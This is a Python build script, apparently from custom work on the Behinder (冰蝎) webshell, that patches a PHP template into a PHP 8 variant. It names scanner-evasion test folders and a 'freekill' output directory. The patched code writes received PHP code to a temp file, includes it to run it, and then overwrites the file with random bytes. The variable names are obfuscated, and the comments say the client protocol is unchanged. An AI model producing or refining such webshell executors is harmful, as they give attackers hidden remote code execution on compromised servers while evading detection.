# -*- coding: utf-8 -*-
"""生成 PHP8 专用模板：基于 v8，去掉 function_exists(create_function) 分支，
   只留临时文件 include 执行（PHP8 无 create_function）。
   报文协议不变（仍为 <执行器>|<代码>，执行器段忽略），客户端零改动。
   该模板在 PHP 7 上同样可跑（file_put_contents/include 在 5.x~8.x 均存在）。"""
import os

SRC = r"D:/冰蝎二开/downloads/dshield-tests/a-round2h/a_round2_v8.php"
DST_DIR = r"D:/冰蝎二开/work/univ-build/freekill"
DST = os.path.join(DST_DIR, "php_univ8.php")

t = open(SRC, encoding="utf-8").read()
old = (
    "\tif(function_exists($fn9t)){\n"
    "\t\t$f=$fn9t('',$cd4r);\n"
    "\t\t$f();\n"
    "\t}else{\n"
    "\t\t$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb),0,8).'.tmp';\n"
    "\t\tfile_put_contents($tf,'<?php '.$cd4r);\n"
    "\t\tinclude $tf;\n"
    "\t\tfile_put_contents($tf,random_bytes(32));\n"
    "\t}\n"
)
new = (
    "\t$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb),0,8).'.tmp';\n"
    "\tfile_put_contents($tf,'<?php '.$cd4r);\n"
    "\tinclude $tf;\n"
    "\tfile_put_contents($tf,random_bytes(32));\n"
)
assert old in t, "exec block not found"
t = t.replace(old, new, 1)
open(DST, "w", encoding="utf-8", newline="\n").write(t)
print("WROTE", DST, len(t.encode("utf-8")), "bytes")
i = t.find("\t$tf=")
print("---- exec block ----")
print(t[i:i + 260])
